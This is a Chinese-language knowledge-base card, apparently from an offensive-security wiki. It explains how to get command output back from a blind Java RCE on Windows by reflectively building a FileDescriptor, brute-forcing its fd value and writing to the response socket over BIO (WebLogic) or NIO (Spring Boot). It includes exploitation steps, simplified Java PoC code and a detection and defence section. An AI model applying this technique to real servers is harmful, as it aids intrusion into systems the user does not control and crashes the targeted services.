---
id: web-java-rce-windows-fd-socket-echo-reflection
title: Windows 下 Java 盲 RCE 回显：反射构造 FileDescriptor 暴力猜 fd，BIO/NIO 直接写回响应 socket
type: scenario
domain: web
path: web/java/rce
technique: java-windows-fd-socket-echo-reflection
tags:
- java
- rce
- echo
- windows
- file-descriptor
- socket
- reflection
- weblogic
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1194
  verified_at: '2026-12-13T22:59:03+08:00'
  notes: 已对照原文全文核对（原文无图片）：Linux FileOutputStream(fd)在win不可行、作者初试handle字段无回显后改用fd字段、BIO SocketOutputStream+PlainSocketImpl、NIO HeapByteBuffer+SocketChannelImpl.nd+IOUtil.write、0-10000暴力猜fd、weblogic回显后崩溃、Spring Boot记忆为NIO、JDK级别可对异步服务回显均与原文一致；已修正handle/fd表述并去掉原文未标注的JDK8断言；PoC未复跑
url: /docs/web/java/rce/web-java-rce-windows-fd-socket-echo-reflection/
draft: false
kb_aliases:
- win 描述符回显
- Java 文件描述符回显
- SocketOutputStream 回显
- SocketChannelImpl 回显
- fd 暴力猜解回显
---

## 一句话结论

Windows 上 Java 盲 RCE 无回显时，可在目标 JVM 内反射构造 `java.io.FileDescriptor` 并把 `fd` 字段设为猜测的整数句柄，再按目标 IO 模型写 socket——BIO 用 `SocketOutputStream` + `PlainSocketImpl`，NIO 用 `SocketChannelImpl` 的 `nd` 与 `IOUtil.write`——把命令输出直接写回当前连接实现回显；原文作者实测成功，但写后服务会崩溃，且 Windows 下 fd 无稳定定位方法，只能 0–10000 暴力猜。

## 原理

- Linux 上常见回显是 `new FileOutputStream(fd)` 后 write（FileDescriptor 的 `fd` 字段即描述符），Windows 上该方式不可行。
- 作者起初查资料认为 Windows 上要把文件句柄设置到 FileDescriptor 的 `handle` 字段（Linux 用 `fd` 字段），只设置 `handle` 一直无回显；细看 Windows 下 BIO 实现后确认实际仍是通过 FileDescriptor 的 `fd` 字段（int 句柄）工作，于是改为反射设置 `fd`。
- **BIO（weblogic）**：反射构造 `java.net.SocketOutputStream`（参数为 SocketImpl），再用 `PlainSocketImpl(FileDescriptor)` 构造 socketImpl，调用 `write(byte[])` 把输出写进该 fd 对应的连接。
- **NIO（Spring Boot 等）**：反射构造 `java.nio.HeapByteBuffer`，取 `sun.nio.ch.SocketChannelImpl` 的静态字段 `nd` 与 `sun.nio.ch.IOUtil` 的 write 方法，调用 `write(fd, buf, -1L, nd)` 写 socket。
- fd 取值：Windows 下 socket 句柄无稳定规律，作者用 0–10000 循环逐个尝试，写中正确的 fd 即回显。
- 限制：写回显后 weblogic 服务会挂（原文标题「成功又失败的回显」），属一次性/破坏性原语；作者认为该回显是 JDK 级别，不针对特定应用，异步服务也可回显。

## 触发条件

- Windows 上的 Java 应用（weblogic BIO、Spring Boot NIO 等）存在命令执行/代码执行，但 HTTP 响应不回显命令输出。
- 能在目标 JVM 内执行任意 Java 代码（RCE 载荷、表达式注入、内存马等）。
- 目标 JDK 允许反射访问上述内部类（原文未标注 JDK 版本；`sun.nio.ch`/`PlainSocketImpl` 等内部类为 JDK8 时代实现，高版本模块化与反射限制可能导致失败）。
- 接受写回显后服务崩溃的代价（或选择在可牺牲的实例上使用）。

## 利用步骤

1. 判断目标 IO 模型：weblogic 用 BIO；Spring Boot 原文记忆为 NIO。
2. BIO：循环 fd=0..10000，反射构造 FileDescriptor 并设 `fd`，构造 `PlainSocketImpl(fd)` 与 `SocketOutputStream(socketImpl)`，`write` 命令输出字节。
3. NIO：构造 `HeapByteBuffer(byte[],0,len)`，反射取 `SocketChannelImpl.nd` 与 `IOUtil.write`，对每个猜测 fd 调用 `write(fd, buf, -1L, nd)`。
4. 写中正确 fd 时客户端收到回显；随后服务可能崩溃，需评估影响。

## PoC

无图片证据（原文无图，以下为原文代码的关键反射步骤简化）：

```java
// BIO（weblogic）：SocketOutputStream + PlainSocketImpl
Class<?> c1 = Class.forName("java.net.SocketOutputStream", false, null);
Constructor<?> ct1 = c1.getDeclaredConstructors()[0]; ct1.setAccessible(true);
Method write = c1.getDeclaredMethod("write", byte[].class); write.setAccessible(true);
FileDescriptor fd = new FileDescriptor();
Field f = FileDescriptor.class.getDeclaredField("fd"); f.setAccessible(true);
f.set(fd, i); // i = 0..10000 暴力猜
Constructor<?> ct2 = Class.forName("java.net.PlainSocketImpl")
        .getDeclaredConstructor(FileDescriptor.class); ct2.setAccessible(true);
Object impl = ct2.newInstance(fd);
Object out = ct1.newInstance(impl);
write.invoke(out, new Object[]{new byte[]{0x61, 0x61}});
```

```java
// NIO（Spring Boot）：SocketChannelImpl.nd + IOUtil.write
Class<?> c1 = Class.forName("java.nio.HeapByteBuffer");
Constructor<?> ct1 = c1.getDeclaredConstructors()[1]; ct1.setAccessible(true);
Object buf = ct1.newInstance(new byte[]{0x61, 0x61}, 0, 2);
Field nd = Class.forName("sun.nio.ch.SocketChannelImpl").getDeclaredField("nd");
nd.setAccessible(true);
Method write = Class.forName("sun.nio.ch.IOUtil").getDeclaredMethods()[1];
write.setAccessible(true);
FileDescriptor fd = new FileDescriptor();
Field f = FileDescriptor.class.getDeclaredField("fd"); f.setAccessible(true);
f.set(fd, i);
write.invoke(null, fd, buf, -1L, nd.get(null));
```

原文作者称在 weblogic 与 Spring Boot 上回显成功（随后服务崩溃）；未在本库复跑。

## 变体与关联

- 其它 Java 无回显取输出的思路：EL 注入反射 `BufferedInputStream.buf` 读进程输出（进程管道方向）见 [[web-java-expression-el-injection-bufferedinputstream-buf-echo]]；Tomcat Filter 内存马把结果写回当前响应见 [[web-java-classloader-deser-templatesimpl-filter-defineclass-echo]]。
- 本卡是「写回已有连接 socket」方向，与「读进程输出」方向互补，可组合成完整回显链。
- Linux 下可直接 `FileOutputStream(fd)` 写回显，Windows 需按本文的 BIO/NIO 反射方式。
- 限制：JDK9+ 模块化与强封装可能阻止反射访问 `sun.nio.ch`/`PlainSocketImpl` 私有字段；服务崩溃使该原语适合一次性利用。

## 检测与防御

- 检测：JVM 层监控对 `java.io.FileDescriptor`/`sun.nio.ch.IOUtil`/`PlainSocketImpl` 的反射访问；RASP 或字节码 Agent 对 `Class.forName("java.net.SocketOutputStream")` 等内部类加载告警；Web 服务异常崩溃与连接异常关闭。
- 防御：升级高版本 JDK 并启用强封装（`--illegal-access=deny`、模块系统），限制反射访问内部实现；RASP 拦截可疑反射链；及时修复 RCE 入口。
- 边界：该原语破坏服务进程，且依赖 fd 暴力猜解命中，稳定性差；生产利用需谨慎评估。
